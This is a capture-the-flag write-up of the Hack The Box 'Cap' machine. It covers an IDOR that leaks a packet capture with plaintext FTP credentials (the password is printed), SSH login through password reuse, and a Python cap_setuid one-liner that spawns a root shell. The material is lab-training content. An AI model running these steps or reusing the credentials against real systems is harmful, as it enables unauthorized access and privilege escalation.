# Cap — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.250.138  

---

## Summary

Cap is a very easy Linux machine from the HTB Starting Point track. It features a web-based network monitoring dashboard running on Gunicorn. The key vulnerability is an **IDOR (Insecure Direct Object Reference)** in the dashboard's PCAP download feature — changing the ID in the URL from `/data/1` to `/data/0` exposes a PCAP file containing plaintext FTP credentials. These credentials grant SSH access as a regular user. Privilege escalation is achieved through **Linux Capabilities** — Python 3.8 has the `cap_setuid` capability set, allowing it to change its effective UID to root.

---

## Attack Chain

```
Nmap Scan → FTP (21), SSH (22), HTTP (80)
  → FTP anonymous login (optional recon)
    → Web dashboard on port 80 → IDOR on /data/0
      → Download PCAP with FTP credentials (nathan:Buck3tH4TF0RM3!)
        → SSH as nathan → user flag
          → Linux Capabilities: python3.8 cap_setuid → root
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.250.138
```

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.3 |
| 22 | SSH | OpenSSH 8.2p1 |
| 80 | HTTP | Gunicorn (Python WSGI) |

### FTP Anonymous Login

```bash
ftp 10.129.250.138
# Username: anonymous
# Password: (blank — press Enter)

ls
get file.pcap
```

FTP allows anonymous access, but the files here are not immediately useful. The real path is through the web application.

### Web Application

Browsing to `http://10.129.250.138` reveals a network monitoring dashboard. The dashboard has a feature to download PCAP captures at URLs like:

```
http://10.129.250.138/data/1
http://10.129.250.138/data/2
```

Each number corresponds to a capture session. The application does not validate whether the requesting user owns the capture.

---

## Exploitation — IDOR (Insecure Direct Object Reference)

### Discovering the Vulnerability

The URL `/data/1` shows capture session 1. By changing the ID to `/data/0`, we access capture session 0 — which belongs to another user and contains sensitive data:

```
http://10.129.250.138/data/0
```

Download the PCAP file from this page.

### Analyzing the PCAP

Open the PCAP in Wireshark and filter for FTP traffic:

```
ftp
```

The capture contains a plaintext FTP login session:

```
USER nathan
PASS Buck3tH4TF0RM3!
```

FTP transmits credentials in cleartext, so anyone capturing network traffic (or accessing old PCAPs) can read them.

---

## User Flag — SSH Access

The FTP credentials are reused for SSH (password reuse):

```bash
ssh nathan@10.129.250.138
# Password: Buck3tH4TF0RM3!

cat ~/user.txt
```

---

## Privilege Escalation — Linux Capabilities

### Discovery

Linux Capabilities allow fine-grained privilege assignment to binaries without granting full root access. Search for binaries with capabilities set:

```bash
getcap -r / 2>/dev/null
```

Output:
```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

**`cap_setuid`** on Python means Python can change its effective user ID to any user — including root (UID 0).

### Understanding Linux Capabilities

Traditional Unix uses a binary privilege model: either you are root or you are not. Linux Capabilities split root's privileges into smaller units:

| Capability | What it allows |
|-----------|---------------|
| `cap_setuid` | Change the process UID (impersonate any user) |
| `cap_net_bind_service` | Bind to privileged ports (< 1024) |
| `cap_dac_override` | Bypass file read/write/execute permission checks |
| `cap_sys_admin` | Broad administrative operations |

When `cap_setuid` is set on an interpreter like Python, it is equivalent to a SUID root binary.

### Exploitation

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

This one-liner:
1. `os.setuid(0)` — changes the effective UID to 0 (root), allowed by `cap_setuid`
2. `os.system("/bin/bash")` — spawns a root shell

```bash
whoami
# root

cat /root/root.txt
```

---

## Flags

| Flag | Method |
|------|--------|
| user.txt | IDOR → PCAP credentials → SSH as nathan |
| root.txt | Linux Capabilities: python3.8 cap_setuid → root shell |

---

## Key Takeaways

- **IDOR (Insecure Direct Object Reference)** — Changing sequential IDs in URLs (`/data/1` → `/data/0`) can expose other users' data. Always test for IDOR by manipulating resource identifiers. This is OWASP A01:2021 (Broken Access Control)
- **FTP Cleartext Credentials** — FTP transmits usernames and passwords in plaintext. Any PCAP capture of FTP traffic reveals credentials immediately. This is why SFTP/SCP should always be used instead
- **Password Reuse** — The FTP password also works for SSH. In penetration testing, always try discovered credentials on all available services
- **Linux Capabilities** — `getcap -r / 2>/dev/null` is an essential privilege escalation check. `cap_setuid` on any interpreter (Python, Perl, Ruby) or on `cp`/`vim` is an instant root path. Check GTFOBins for exploitation methods
- **FTP Anonymous Access** — Always attempt anonymous FTP login (`anonymous` / blank password) during enumeration
